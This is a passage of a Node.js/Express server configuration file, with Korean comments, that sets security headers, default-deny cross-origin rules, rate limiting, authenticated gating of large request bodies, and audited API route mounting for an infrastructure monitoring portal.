  "script-src 'self' 'unsafe-eval'",
  "style-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net https://fonts.googleapis.com",
  "font-src 'self' data: https://cdn.jsdelivr.net https://fonts.gstatic.com",
  "img-src 'self' data: blob:",
  "connect-src 'self'",
  "object-src 'none'",
  "base-uri 'self'",
  "frame-ancestors 'none'",
].join('; ');
const CSP_HEADER = process.env.CSP === 'off' ? '' : (process.env.CSP || DEFAULT_CSP);
// 보안 잔여 11-27 L13: env 정책(CSP=off · 넓은 connect-src)은 바꾸지 않고(운영자 결정) 기동 때 한 번 경고한다 — 백업 복원으로 옛 값이 되살아나도 알 수 있게.
for (const n of cspEnvNotes(process.env.CSP)) console.warn(n);
// v2.767(점검 R2-B4-3): '/intro 경로인가' 판정은 하나 — CSP 완화 분기와 아래 SPA 폴백의 404 가 같은 함수를 쓴다.
//   예전에는 확장자 없는 /intro/<아무거나> 가 SPA 폴백으로 **메인 포탈 index.html** 을 받으면서 경로만 보고 INTRO_CSP
//   ('unsafe-eval')를 달았다 — 위 ⚠ 가 금지한 '완화 정책을 앱 전체로 넓히기' 가 URL 하나로 성립했다.
const isIntroPath = (p) => p === '/intro' || p.startsWith('/intro/');
app.use((req, res, next) => {
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('X-Frame-Options', 'DENY');            // 웹에 iframe 없음 → 클릭재킹 차단
  res.setHeader('Referrer-Policy', 'no-referrer');
  res.setHeader('X-Permitted-Cross-Domain-Policies', 'none');
  if (req.secure || req.get('x-forwarded-proto') === 'https') {
    res.setHeader('Strict-Transport-Security', 'max-age=15552000; includeSubDomains'); // 실제 HTTPS일 때만
  }
  if (CSP_HEADER) {
    const policy = isIntroPath(req.path) && !process.env.CSP ? INTRO_CSP : CSP_HEADER;
    // 보안 잔여 11-27 L13: 기본 정책일 때만 같은 호스트 ws/wss 를 덧붙인다(사용자 env 정책 · /intro 는 그대로).
    //   Host 는 원 Host 헤더 — req.hostname 은 TRUST_PROXY 면 X-Forwarded-Host 를 따른다(쓰지 않는다).
    res.setHeader('Content-Security-Policy', policy === DEFAULT_CSP ? withConnectSources(DEFAULT_CSP, sameHostWsSources(req.headers.host, { secure: req.secure })) : policy);
  }
  next();
});

// CORS: SPA는 API와 동일 출처라 교차출처 불필요 → 기본은 교차출처 차단(과거 와일드카드 '*' 제거).
// 별도 출처가 필요하면 CORS_ORIGINS(콤마 구분)로 명시 허용.
const CORS_ORIGINS = (process.env.CORS_ORIGINS || '').split(',').map((s) => s.trim()).filter(Boolean);
app.use(cors(CORS_ORIGINS.length ? { origin: CORS_ORIGINS } : { origin: false }));
// 응답 gzip 압축(큰 JSON만, 비동기) + 레이트 리밋(폭주/DoS 방어). 헬스/정적/메트릭은 제외.
app.use(compression());
// 랙 13회차 W13-2(구조 재설계): '다시 시도해도 같은 503' 을 응답 머리(`X-Portal-Retry: no`)로 — 웹은 본문을 엿보지 않고 머리로 재시도를 정한다.
//   ⚠ 자리: **압축(compression) 바로 뒤 · 모든 라우터 앞**. 압축은 res.json 을 통째로 바꿔 res.end 로 직접 보내므로, 이 미들웨어가 압축 **앞**에 있으면
//   그 래퍼가 한 번도 불리지 않는다(14회차 W14-1 재현: 13회차 판은 실제 서버에서 머리가 한 번도 붙지 않아 지속 503 을 웹이 세 번 요청했다).
//   라우터보다 뒤로 옮기면 그 앞 라우터의 지속 503 이 머리 없이 나간다. res.json 을 바꾸는 미들웨어를 새로 들이면 이것보다 앞에 둘 것(test/persistent503Header.test.js ④ ⑤).
app.use(persistent503Header());
// v3.111(작업 기록 설계 정렬 A4 · A5): 감사 미들웨어에 닿기 **전에** 끝난 변경 요청 · 민감 조회의 거부 · 실패(인증 401 · OTP 미등록 403 · 마운트 권한 403 ·
//   아래 전역 요청 제한 429 · 본문 파서 400 · 413)를 남긴다 — 그래서 요청 제한 **앞**이다. 감사 미들웨어까지 간 요청은 그쪽이 남긴다(두 줄 없음).
app.use(auditEarlyMiddleware);
app.use(rateLimit({ skip: (req) => {
  // 48회차 F3(재현): express 라우팅은 대소문자를 가리지 않는다 — '/API/...' 가 제한을 건너뛰고 같은 라우트에 닿았다(v2.506 toolGate 와 같은 갈래).
  const p = String(req.path || '').toLowerCase();
  return p === '/api/health' || p === '/metrics' || p === '/dl' || p.startsWith('/dl/')
    || !p.startsWith('/api'); // 정적 자산/SPA는 제한 제외
},
// v3.131.1(반증 2차 E3): 요청 제한에 막힌 엣지 요청도 거부 기록에 남긴다 — 예전에는 429 가 본문 파서 · central 라우터보다 앞에서 끝나
//   데이터 흐름 지도에 '막혔다' 는 흔적이 없었다(연결이 시간이 지나 '낡음' 이 될 뿐 원인이 안 보였다). `/api/central` 아래인지는 함수가 가른다.
onLimit: (req, info) => recordCentralRateReject(req, info) }));
// Lightweight request logging for the log viewer (skip the log endpoint itself).
// ⚠ 위치: **본문 파서(express.json) 앞**이다(v2.498). 뒤에 두면 본문 수신 시간과 최대 16MB 동기
// JSON.parse 가 계측에서 빠져, 고RTT 사이트에서 수 MB 를 올리는 위임 push 가 '빠른 라우트' 로
// 찍히고 이 프로세스의 가장 큰 단일 블로킹 사건이 표에 안 잡힌다. 레이트리밋 뒤에 두어 429 의
// 라이브 로그 동작은 예전과 같게 유지한다.
// v2.498: 같은 자리에서 성능 측정도 한다 — 요청당 비용은 Map set/delete + 카운터뿐이고,
// 임계를 넘은 요청만 링에 남는다(perf/monitor.js). 라이브 로그 한 줄의 형식·조건은 그대로 유지한다
// (진단·로그 화면 회귀 방지). 클라이언트가 끊은 요청(finish 없이 close)은 로그에는 남기지 않고
// 성능 측정에만 status 499 로 넣는다 — 웹 GET 은 20초에 스스로 끊으므로 그 사실이 튜닝의 핵심 단서다.
app.use((req, res, next) => {
  const url = scrubEventPath(req.originalUrl.split('?')[0]);   // v3.52 이벤트 받는 주소의 비밀을 기록에 싣지 않는다(⑬)
  if (url === '/api/admin/logs') return next();
  const start = Date.now();
  // 성능 집계는 **API 요청만** 한다 — 정적 자산(해시 파일명)까지 넣으면 라우트 키가 빌드마다
  // 새로 생기고 표가 잡음으로 덮인다. 라이브 로그 한 줄은 예전처럼 전 경로에 남는다.
  const isApi = url.startsWith('/api');
  // v2.583: 요청 ID — 브라우저가 보낸 X-Request-Id(형식 검사) 또는 서버가 만든 값. 로딩 화면·느린 요청·
  // 라이브 로그가 같은 ID 를 싣는다(perf/requestId.js). 응답 헤더로도 돌려준다.
  const rid = isApi ? (sanitizeRid(req.get('x-request-id')) || newRid()) : '';
  if (rid) { req.reqId = rid; try { res.setHeader('X-Request-Id', rid); } catch { /* 헤더 이미 전송 */ } }
  const perfId = isApi ? beginRequest({ method: req.method, path: url, rid, userOf: () => req.user?.username || '' }) : null;
  let settled = false;
  const settle = (aborted) => {
    if (settled) return;
    settled = true;
    const ms = Date.now() - start;
    if (!aborted) {
      const level = res.statusCode >= 500 ? 'error' : res.statusCode >= 400 ? 'warn' : 'info';
      // 뒤에 붙인 `#<요청 ID>` 는 v2.583 — 로딩 화면에 보인 ID 로 이 줄을 찾는다(앞부분 형식은 그대로).
      pushLog(level, `${req.method} ${url} ${res.statusCode} ${ms}ms${rid ? ` #${rid}` : ''}`);
    }
    if (!isApi) return;
    try {
      // express 가 매칭한 템플릿(`baseUrl + route.path`)이 남아 있으면 그것을, 아니면 경로의 식별자
      // 세그먼트를 마스킹한 키를 쓴다(카디널리티 유계). 두 방식이 섞여 같은 라우트가 갈라지지 않게
      // 템플릿은 '/api' 로 시작할 때만 채택한다(라우터 dispatch 후 baseUrl 이 복원되는 경우 대비).
      const tmpl = req.route?.path ? `${req.baseUrl || ''}${req.route.path === '/' ? '' : req.route.path}` : '';
      // **라우터가 매칭하지 못한 요청은 경로를 키로도, 레코드로도 남기지 않는다.**
      // 판정 기준은 상태코드가 아니라 `req.route` 부재다 — 상태코드로 나열하면 본문 파서가 내는
      // 400(request aborted)·413 같은 경로가 빠져나가 임의 경로로 라우트 표와 느린 요청 링을
      // 채울 수 있다(미인증으로 도달 가능 — 적대적 리뷰가 재현). 마스킹된 경로만 남긴다.
      const dispatched = !!(tmpl && tmpl.startsWith('/api'));
      const route = dispatched ? tmpl.slice(0, 120) : `/api/__predispatch_${aborted ? 499 : res.statusCode}__`;
      endRequest(perfId, {
        method: req.method,
        // 매칭 전에 끝난 요청은 원경로 대신 마스킹 결과만 남긴다(증거 링 오염 차단).
        path: dispatched ? url : routeKeyOf({ path: url }),
        route,
        status: aborted ? 499 : res.statusCode, ms,
        user: req.user?.username || '', bytes: Number(res.getHeader('Content-Length')) || null,
        expectSlow: !!res.locals?.perfExpectSlow, rid,
      });
    } catch { /* 계측 실패는 무시 */ }
  };
  res.on('finish', () => settle(false));
  res.on('close', () => settle(!res.writableEnded));
  next();
});

// 사이트 위임 수집의 인벤토리 push(/api/central/inventory)만 수MB가 될 수 있어 큰 한도를 적용.
// 그 외 모든 라우트는 기본 1mb로 제한해 메모리/요청 남용 면적을 줄인다.
// 한도 16mb: 실제 사이트 push는 수백 KB~수 MB 수준 — 64mb는 동기 JSON.parse가 최악 수 초
// 이벤트 루프를 막는 것을 허용하는 과대 한도였다(필요 시 JSON_BODY_LIMIT로 상향 가능).
// ⚠ v2.538(저장 데이터·외부 공격면 감사): 예전에는 아래 마운트들이 **토큰 검사보다 먼저** 16MB 를
// 통째로 읽어 JSON.parse 했다 — 토큰 없는 요청도 마찬가지였다. 실측(목 서버): 무토큰 15MB 1건에
// RSS 171→225MB, 6건 동시 409MB, 응답은 그 뒤에야 403. 인증 없이 프로세스 메모리를 밀어 올리는
// 경로다. 이제 `bigJsonGate` 가 **요청이 이미 유효한 토큰/세션을 들고 있을 때만** 큰 파서를 태우고,
// 아니면 next() 로 넘긴다 — 그러면 전역 1MB 파서가 Content-Length 만 보고 413 으로 끊거나(본문을
// 읽지 않는다) 라우터 인증이 401/403 을 낸다. 인증은 여전히 각 라우터가 한다(이 게이트는 '파싱 허가'
// 일 뿐 권한 판정이 아니다). 마운트 목록은 그대로 두었다(v2.517·v2.520 테스트가 이 줄들을 고정한다).
const BIG_JSON = bigJsonGate(express.json({ limit: process.env.JSON_BODY_LIMIT || '16mb', verify: sealScanVerify }), {
  // v2.617(SEC-1): 신원도 돌려준다 — 요청자(엣지·사용자)당 동시 슬롯 상한에 쓴다. 공유 토큰은 이름을 검증할 수 없으므로
  //   주장된 이름(64자)을 쓴다(공유 토큰 보유자는 이미 엣지 신뢰 경계 안이다). 인증 판정 자체는 예전과 같다.
  central: (req) => { const a = resolveCentralAuth(req); return a.ok ? { ok: true, agent: a.agent || String(req.get('X-Agent-Name') || req.query?.agent || '').slice(0, 64) } : false; },
  session: (req) => resolveTokenUser((req.get('Authorization') || '').replace(/^Bearer\s+/i, '')) || false,
  // v2.620(RECENT2620-03·SEC2620-06): 세션 풀은 그 라우트를 통과할 사용자만 — viewer 가 느린 본문으로 관리자 작업을 503 으로 막지 못하게.
  sessionAllowed: (_req, u, full) => sessionBigBodyAllowed(u, full, { permsOf: rolePermissionSet, scoped: (x) => !!scopedVcenterIds(x, store.get()) }),
}, {
  // v2.620(RECENT2620-04): 게이트 503 도 엣지별 거부 기록에 남긴다(이름은 개별 토큰이면 그 이름, 아니면 주장된 값 — 검증 안 됨).
  onReject: (req, { cls, who, status, len, reason }) => {
    if (cls !== 'central') return;
    // v3.131.1: 이름 · 경로 칸은 라우터 훅과 같은 함수로(요청 원문 경로를 키로 쓰지 않는다 — `/inventory/x` · `/INVENTORY` 가 다른 칸이 됐다).
    recordCentralGateReject(req, { who, status, len, reason });
  },
});
app.use('/api/central/inventory', BIG_JSON);
app.use('/api/central/inv-live', BIG_JSON);   // v3.86 인벤토리 보관 실시간 칸 push — 그 vCenter 전 VM 의 NIC · 디스크 · UUID(guest-disk 와 같은 크기 등급)
app.use('/api/central/guest-disk', BIG_JSON); // 게스트 디스크 push(v2.466) — inventory 와 동종(그 vCenter 전 VM+파티션). 1mb 기본이면 대형 site vCenter 가 413 으로 조용히 실패
app.use('/api/central/vmseries', BIG_JSON);   // 실시간 스파이크 push(v2.510) — 엣지가 700KB 청크로 보내지만 base64 BLOB 이라 1mb 기본을 넘을 수 있다(413 = 조용한 소실)
app.use('/api/central/agent-config', BIG_JSON); // 엣지 설정 통합 push(다수 파일)
// v2.503(성능 감사 F-2): 스토리지·PDU push 는 **청크도 gzip 도 없이** 한 번에 올라가고 있었다.
// 스키마상 스토리지 장비 1대가 약 20~30KB 이고 엣지당 상한이 500대(`MAX_DEVICES_PER_AGENT`)라
// 장비 35~50대만 넘어도 기본 1MB 를 초과한다. 413 은 `resilientFetch` 의 재시도 대상이 아니라
// **그 법인 데이터가 조용히 전량 소실**된다(guest-disk 가 v2.466 에 겪은 것과 같은 사고).
// 엣지 쪽은 gzip 을 붙였지만 express.json 의 limit 은 **해제 후 길이**라 한도도 함께 올려야 한다.
app.use('/api/central/storage-data', BIG_JSON);
app.use('/api/central/part-faults', BIG_JSON);  // 파트 장애 push(v2.547) — 열린 장애가 많은 법인이 1mb 기본을 넘으면 413 = 조용한 소실
app.use('/api/central/disk-bad', BIG_JSON);     // 디스크 배드 섹터 이력 push(v3.8.0) — 25대 묶음이라도 첫 점검(전량)은 서버당 기록 수천 건이 될 수 있다(413 = 조용한 소실)
app.use('/api/central/edge-log-result', BIG_JSON);  // 엣지 로그 폴백 회신(v2.549) — 로그 400줄 × 줄당 최대 2,000자면 1mb 기본을 넘고, 413 은 재시도 대상이 아니라 조용한 소실이 된다
// 엣지 로그 **연합 조회** 결과(v2.561) — v2.549 가 형제 경로만 등록해 이쪽이 빠져 있었다.
// 실측: 500행(`checksLogs.js` 의 limit 상한) × vCenter 이벤트 message 1,900자 = 981KB 로 기본 1mb 에 닿고
// 2,000자면 1,079KB 로 넘는다. 413 은 재시도 대상이 아니라 **그 조회 결과의 조용한 전량 소실**이고,
// 중앙은 결과가 없으면 영원히 `{state:'pending'}` 을 돌려주므로 화면이 무한 대기가 된다.
app.use('/api/central/log-query-result', BIG_JSON);
app.use('/api/central/rma-result', BIG_JSON);   // v2.591 PR-9: RMA 명령 출력(RMA_MAX_OUTPUT·제어문자 이스케이프로 1MB 초과 가능) — 413 은 조용한 소실
// v2.971: 베어메탈 스토리지 위임 결과 — 잡 하나에 그 엣지의 서버 **전부**가 실리고(서버 1대 단위가 아니었다 — archScan 허용 목록 정정),
//   디스크별 누적 카운터(서버당 디스크 수 × 6 수)가 붙어 1mb 기본을 넘을 수 있다(413 = 조용한 소실). 엣지는 gzip 으로 보낸다.
app.use('/api/central/bmstor-result', BIG_JSON);
// v2.590 D2: svcmon 엣지 보고 — 행 2,000 + 메타(경로·호스트·점검명)가 한 청크에 실리면 1mb 기본을 넘는다(실측 5,000항목 1.09MB → 413).
// 엣지가 메타를 청크마다 나누고 413 이면 청크를 줄여 다시 나누지만, 한도를 넉넉히 두는 것이 1차 방어다.
app.use('/api/central/svcmon-report', BIG_JSON);
app.use('/api/central/vm-clone-report', BIG_JSON); // VM 백업 위임 보고(v2.793) — 위임 잡 200개 × 이력 30·원장 30 이면 1mb 기본을 넘을 수 있다(413 = 조용한 소실)
app.use('/api/central/pdu-data', BIG_JSON);
app.use('/api/central/hyperv-data', BIG_JSON); // v3.133: Hyper-V 스냅샷(등록마다 VM 목록 — 기본 본문 상한을 넘는다)
// v2.517: SAN 스위치 push 가 **전체 포트**로 바뀌었다(`sanswitch/push.js` 머리말 — gzip 실측 근거).
// 엣지는 700KB 청크 + gzip 으로 보내지만 express.json 의 limit 은 **해제 후 길이**라 기본 1MB 로는
// 포트 수가 많은 디렉터 1대가 단독 청크로 413 이 될 수 있다(413 = 그 법인 데이터의 조용한 전량 소실).
// 포트 사용량(sanswitch-perf)도 같은 축이라 함께 올린다(v2.517 에 상태 payload 가 더해졌다).
app.use('/api/central/sanswitch-data', BIG_JSON);
app.use('/api/central/sanswitch-perf', BIG_JSON);
// v2.727(감사 D-03): SAN 스위치 연결 테스트 **대행 결과 회신**(v2.421) — 본문 상한 산수가 1MB 를 넘을 수 있다:
//   추적 로그 600줄 × 2,000자(엣지 `testDiag.js makeTracer` 상한 = 중앙 `testRuns.js sanitizeResult` 상한) = 최대 1.2MB
//   + CLI 원문 40 × 4,000자(160KB) + 섹션 64 × 2,000자(128KB). verbose(ssh2 debug) 테스트가 디렉터(포트 512~768·명령 20여 개)에서
//   그 상한을 채우면 기본 1MB 파서가 413 을 주고, 413 은 재시도 대상이 아니라 중앙 run 은 시한까지 'running' → 화면은 '엣지 무응답' 으로
//   읽는다(실제로는 결과가 컸다). ⚠ 정직 기록: 실측이 아니라 상한 산수다 — 정상 테스트는 수십 KB 다.
app.use('/api/central/sanswitch-test-result', BIG_JSON);
// v2.935(C-②): Flow Vision 플로우 작업 대행 결과 — 명령 32개(플로우 16 × 만들기 · 보기) × 출력 16KB(flowCmd OUT_MAX) = 512KB 에 JSON 이스케이프가
//   붙으면 기본 1MB 를 넘을 수 있다(413 = 결과 소실 · 작업은 시한까지 '엣지 실행 중'). 상한 산수이고 실측이 아니다.
app.use('/api/central/sanswitch-flow-result', BIG_JSON);
// v2.608: CVP push — 장비 레코드(포트 구성·부품·BGP)와 원시 표본이 청크 700KB 로 오지만 해제 후 1MB 를 넘을 수 있다(413 = 조용한 소실).
app.use('/api/central/cvp-data', BIG_JSON);
app.use('/api/central/cvp-cfg', BIG_JSON);   // v3.60 — 가린 설정 판(gzip base64)과 장비 상태(수백 대)는 해제 후 1MB 를 넘을 수 있다(413 = 조용한 소실)
app.use('/api/central/cvp-l3', BIG_JSON);    // v3.62 — 경로 표(장비당 최대 8000줄) 8대씩은 해제 후 1MB 를 넘는다(413 = 조용한 소실)
app.use('/api/central/cvp-flow', BIG_JSON);  // v3.62 — 흐름 구간 24개 × 상위 N 190행(+ 장비 합계)은 해제 후 1MB 를 넘을 수 있다(413 = 조용한 소실)
app.use('/api/central/isidu-data', BIG_JSON);   // v2.736 — 사용자 폴더 수천 개 × 스캔 여러 건(해제 후 1MB 를 넘는다 — 413 은 조용한 소실)
app.use('/api/central/veeam-run-result', BIG_JSON);   // v2.818 — 세션 묶음(최대 50 × VM 작업 500)은 1mb 기본을 넘을 수 있다 — 413 은 조용한 소실
app.use('/api/central/veeam-data', BIG_JSON);   // v2.751 — Veeam 서버별 VM 표(5,850 VM 규모면 해제 후 1MB 를 넘을 수 있다 — 413 은 조용한 소실)
app.use('/api/central/bareos-op-result', BIG_JSON);   // v2.824 — 법인 Director 대행 회신(대조의 .jobs·최근 실행 행·작업 로그 4000줄은 1mb 기본을 넘을 수 있다 — 413 은 조용한 소실)
app.use('/api/central/pwrotate-result', BIG_JSON);   // v3.92 — AD 컴퓨터 목록(법인당 최대 2만 대 요약)은 1mb 기본을 넘는다 — 413 은 조용한 소실
app.use('/api/central/onefs-op-result', BIG_JSON);    // v3.89.0 — 아이실론 OneFS 대행 회신(목록 응답 최대 3MB — 1mb 기본을 넘는다)
// '현재 사용자' push(v2.520) — 레코드에 계정명 목록이 붙어 대상이 많은 법인은 1MB 기본을 넘을 수
// 있다. express.json 의 limit 은 **gzip 해제 후 길이**라 gzip 만으로는 413 이 해결되지 않는다.
app.use('/api/central/curuser', BIG_JSON);
// 실제 OS 게스트 조회 결과(v3.73) — 엣지 청크는 300레코드 · 700KB 이하지만 기본 1MB(해제 후 길이)와의 여유가 좁다(413 은 재시도되지 않는다).
app.use('/api/central/os-scan', BIG_JSON);
// 통신 점검 엣지 보고(v2.552) — 링크 최대 500개 × 단계 6개 상세라 1MB 기본을 넘을 수 있다.
// 413 은 재시도 대상이 아니라 **그 엣지 측정분의 조용한 전량 소실**이 된다(v2.517 규약).
app.use('/api/central/link-check', BIG_JSON);
app.use('/api/central/svc-status', BIG_JSON);   // v3.54 포탈 서비스 상태 — 엣지 측정 보고(대상 수천 개 × 행 · gzip 해제 뒤 1MB 를 넘을 수 있다)
// ⚠⚠ v2.574 SEC-11 — IP 스캔 결과. 중앙의 `slice(0, 8000)`(`routes/central.js:1336`)은 **파싱 후**라
//   보호가 되지 않고, 엣지(`agent/ipScanWorker.js:36`)는 자르지 않는다. 실측(실제 레코드 형태
//   `{ip, openPorts[], services[], hostname}` — `ipam/scan.js:269`, 레코드당 133B):
//   5,000건 0.633MB 통과 / **8,000건 1.016MB → 413** / 10,000건 1.270MB → 413.
//   즉 **코드가 선언한 상한(8,000)이 이미 기본 1MB 를 넘는다**. 413 은 `resilientFetch` 재시도
//   대상이 아니라 그 주기 IP 대장이 **조용히 전량 소실**된다(v2.517 규약).
app.use('/api/central/ip-scan-result', BIG_JSON);
// 형제 — iDRAC 스캔 결과도 같은 이유(대역이 넓으면 발견 호스트가 수천 건).
app.use('/api/central/idrac-scan-result', BIG_JSON);
// v2.613 DEPS2613-07·08: 본문이 함대 규모에 비례하는 두 경로 — GPU 게스트(호스트+VM+진단 vCenter 당 200건)와 베어메탈 함대
//   (등록 서버 수 비례 — 이 현장 1,135대). 엣지가 gzip 으로 보내도 express.json 의 limit 은 **해제 후 길이**라 함께 올린다.
app.use('/api/central/gpu-guest-data', BIG_JSON);
app.use('/api/central/fleet', BIG_JSON);
app.use('/api/central/focus-mon/sync', BIG_JSON); // v2.976 집중 모니터링 — 끊겼던 동안 쌓인 표본(대상 20 × 최대 10분)이 해제 후 1MB 를 넘을 수 있다(413 = 조용한 소실)
// v2.613 CONTRACT2613-08(반증): `/api/central/capacity-report`(rows ≤64 — 중앙이 잘라 받는다)·`/api/central/result`(스캔 found[] 뿐,
//   unreachable·notIdrac 은 개수)는 **작아서 등록하지 않음** — 다음 감사가 같은 후보를 다시 세지 않게 적어 둔다.
// 대상 가져오기는 XLSX 를 base64 로 실을 수 있어(2,000행 규모 ~1MB 초과 가능) 큰 한도를 준다.
// 로그 분석 붙여넣기(v2.583) — 폐쇄망 현장이 다른 서버의 journalctl 출력을 붙여넣는다(라우트가 8MB 상한을 다시 건다).
app.use('/api/admin/log-analysis/paste', BIG_JSON);
app.use('/api/admin/pwrotate/ledger/offsite-test', BIG_JSON);   // v3.92 — 포탈 밖 사본(봉인 JSON) 복원 시험: 8,000대 규모는 1MB 를 넘는다(라우트가 16MB 에서 다시 자른다 · 세션 풀 · 관리자만)
// 7b: 서버 등록 CSV/Excel(파일 4MB → base64 약 5.4MB — 전역 1MB 파서면 413). 세션 풀 · 관리자만(sessionBigBodyAllowed) · 본문 상한은 라우트가 다시 본다.
app.use('/api/tools/bm-usage/onboard/analyze', BIG_JSON);
app.use('/api/tools/bm-usage/onboard/apply', BIG_JSON);
app.use('/api/settings/key-vault/import/preview', BIG_JSON);   // 키볼트 계정 가져오기(파일 4MB → base64 약 5.4MB) — 본문 상한은 라우트가 다시 본다
app.use('/api/settings/key-vault/import/apply', BIG_JSON);
app.use('/api/svcmon/targets/import', BIG_JSON);
app.use('/api/svcmon/targets/hostmap/parse', BIG_JSON);
// TRUST_PROXY(v2.428, 구성도 미스매치 #8): 중앙/엣지가 HAProxy·nginx 뒤에 있으면 홉 수(예 1)를 지정 — req.ip 가 X-Forwarded-For 의
// 실제 클라이언트가 되어 레이트리밋 버킷·감사 IP·수집 인증 거부 로그가 프록시 IP 로 뭉치지 않는다. 프록시가 없으면 절대 켜지 말 것
// (아무 클라이언트나 X-Forwarded-For 로 IP 를 속인다). HAProxy 는 http 모드에서 `option forwardfor` 필요.
if (process.env.TRUST_PROXY) app.set('trust proxy', /^\d+$/.test(process.env.TRUST_PROXY) ? Number(process.env.TRUST_PROXY) : process.env.TRUST_PROXY);
// v2.741(EDGE-02): 수집기 라우터는 전역 JSON 파서보다 **먼저** 마운트한다 — 그래야 라우트별 한도(set-password 4kb·isidu-run 4kb·
//   isidu-test 16kb 등)가 실제로 적용되고 토큰 검사가 본문 파싱보다 앞선다(routes/collector.js tokenFirst). 예전에는 전역 1MB 파서가
//   먼저 돌아 토큰 없는 요청도 1MB 까지 읽고 파싱했으며 라우트에 적힌 한도는 한 번도 적용되지 않았다. 이 라우터의 POST 는 전부
//   자기 파서를 갖는다(전역 파서에 기대는 경로 없음). ⚠ 이 줄을 아래로 되돌리지 말 것.
app.use('/api/collector', collectorRouter);            // token-gated agent export (no user auth)
// v3.52 물리서버 장애 바로 받기(⑬) — 장비(iDRAC)가 보내는 Redfish 이벤트. 사용자 인증이 없다(주소 비밀 · Context HMAC · 꺼지면 404).
//   전역 JSON 파서보다 먼저 — 비밀을 본 뒤에만 본문(64KB)을 읽는다(collector 와 같은 이유). ⚠ authMiddleware 를 붙이지 말 것(장비는 세션이 없다).
app.use('/api/bm-events', bmEventsRouter);
app.use(express.json({ limit: '1mb', verify: sealScanVerify }));
// 보안 잔여 11-27 G2 후속 반증 S-3(재현): 비밀 칸(비밀번호 · 토큰 · 키)의 봉인 모양 값(enc$1$…)은 400 — 엣지 자기등록 collectorToken · 범위 admin guestPass 한 줄이
//   평문 설치 전체의 비밀 저장을 멈췄다(_keyMissing). 전역 파서(+ 위 BIG_JSON) **바로 뒤 · 모든 /api 라우터 앞**이어야 한다 — verify 의 원문 사전 거름이 깨끗한 본문은
//   순회하지 않는다. 제외 · 근거는 security/sealedInput.js(회귀 test/secResidual1127G2Input.test.js I4 가 이 위치를 고정).
//   v3.131.1: 엣지 요청(/api/central)이 여기서 막히면 중앙 라우터의 기록 훅까지 가지 못한다 — 거절을 거부 기록에 남긴다(데이터 흐름 지도 · 이름 · 경로 칸은 라우터 훅과 같은 규칙).
app.use(sealedInputGuard({ onReject: (req, info) => recordCentralInputReject(req, info) }));

app.use('/api/central', centralRouter);                // token-gated agent<->central (no user auth)
/*
 * 외부 포탈용 공개 조회 API(v2.562) — **키 기반**이라 사용자 세션 미들웨어를 타지 않는다
 * (collector·central 과 같은 층). 인증·범위·허용목록은 라우터 안에서 직접 판정한다
 * (`publicapi/auth.js` + `publicapi/allowlist.js`).
 * ⚠ `authMiddleware`·`requireEnrolled` 를 붙이지 말 것 — 세션 사용자와 키 사용자가 한
 *   라우터에 섞이면 판정이 흐려진다(머리말 참조). 조회 전용이므로 BIG_JSON 도 필요 없다.
 */
app.use('/api/v1', publicApiRouter);
app.use('/dl', dlSourceRouter);                        // 중앙 업그레이드 소스(versions.json + 번들, 공개)
app.use('/metrics', metricsExportRouter);              // Prometheus/OTel 익스포터(선택 토큰)
app.use('/api/auth', auditRouteOwnedMiddleware, authRouter); // public: login / config / me · v3.111 A3: 쓰기 감사(라우트가 남긴 요청은 성공 줄을 더하지 않는다 · 로그인은 라우트가 전부 남긴다)
// auditMiddleware 필수(감사): /api/upgrade 는 '함대 전체를 새 버전으로 교체'하는 권능이라
// 감사 추적이 가장 필요한 라우터인데 v2.399 까지 빠져 있었다(admin·remote 만 걸려 있었음).
// 미들웨어는 2xx 상태변경 요청만 기록하므로 조회 트래픽에는 영향이 없다.
app.use('/api/upgrade', authMiddleware, requireEnrolled, auditMiddleware, upgradeRouter); // admin-gated auto-upgrade control
app.use('/api/admin', authMiddleware, requireEnrolled, auditMiddleware, adminRouter);     // admin-gated vCenter management
app.use('/api/remote', authMiddleware, requireEnrolled, auditMiddleware, remoteRouter);   // remote access (HAProxy/SSH/RDP)
// requirePerm('insights'): 기능 권한을 서버에서 강제(v2.289 #7). 과거엔 authMiddleware+requireEnrolled
// 만이라 'insights' 권한 없는 계정도 API 직접 호출이 가능했다(프론트 메뉴만 숨김). CLAUDE.md
// '기능 권한은 서버가 진실의 원천' 규칙 적용. admin 은 항상 전 권한.
app.use('/api/insights', authMiddleware, requireEnrolled, requirePerm('insights'), auditRouteOwnedMiddleware, insightsRouter); // FinOps·이상탐지·예측·보안·토폴로지·인시던트·ChatOps
// v2.506(감사 S1 N-2): `requirePerm('svcmon')` 추가. 예전에는 authMiddleware+requireEnrolled 만
// 있어 **로그인한 아무 계정이나** `GET /api/svcmon/state?limit=2000` 으로 전 법인 감시 대상의
// host(내부 IP/FQDN)·점검 포트·경로를 전량 페이징할 수 있었다(`/edges` 는 각 법인 엣지의 관측
// 소스 IP·포탈 포트까지). 바로 위 `/api/insights` 는 이미 requirePerm 을 강제하고 있었고,
// 같은 라우터의 로그 파일 라우트도 편집 권한을 요구했는데 `/state`·`/edges`·`/templates` 만
// 무가드였다(게이팅 비대칭). svcmon 에는 vCenter scope 축이 없어 범위 제한 계정도 전량을 본다.
// 엣지 수집은 `/api/central/svcmon-*`(개별 토큰) 을 쓰므로 이 게이트에 영향받지 않는다(확인함).
app.use('/api/svcmon', authMiddleware, requireEnrolled, requirePerm('svcmon'), auditMiddleware, svcmonRouter);   // 성능점검(HostMonitor식 서비스 모니터링) · v2.689 I3: 2xx 변경 감사(읽기성 POST 제외 — audit.js AUDIT_SKIP)
app.use('/api/capacity', authMiddleware, requireEnrolled, auditSensitiveReadMiddleware, capacityRouter); // 리소스 적정성 진단(라우터 내부 admin 강제)
// auditMiddleware: 대상 추가/삭제·vCenter 시드·엣지 동기화가 전부 admin 전용 상태변경이다.
app.use('/api/ping', authMiddleware, requireEnrolled, auditMiddleware, pingRouter);       // 네트워크 Ping 모니터링(조회=인증, 대상관리=관리자)
app.use('/api', authMiddleware, requireEnrolled, auditMiddleware, api);  // protected resource endpoints · v2.689 I3: 2xx 변경 감사(읽기성 POST 제외 — audit.js AUDIT_SKIP)
archSetApp(app); // v2.614 아키텍처 점검 — 마운트 수준 게이트·BIG_JSON 등록을 app 라우터 스택에서 읽는다(라우터 마운트 뒤 1회)

// 외부 공개용 소개 페이지 — 로그인 없이 접근 가능한 정적 데모(/intro, /intro/light.html).
// 실데이터·API와 완전히 분리된 셀프부트 페이지라 인증 미들웨어를 타지 않는다.
if (fs.existsSync(config.introDir)) {
  app.use('/intro', express.static(config.introDir, {
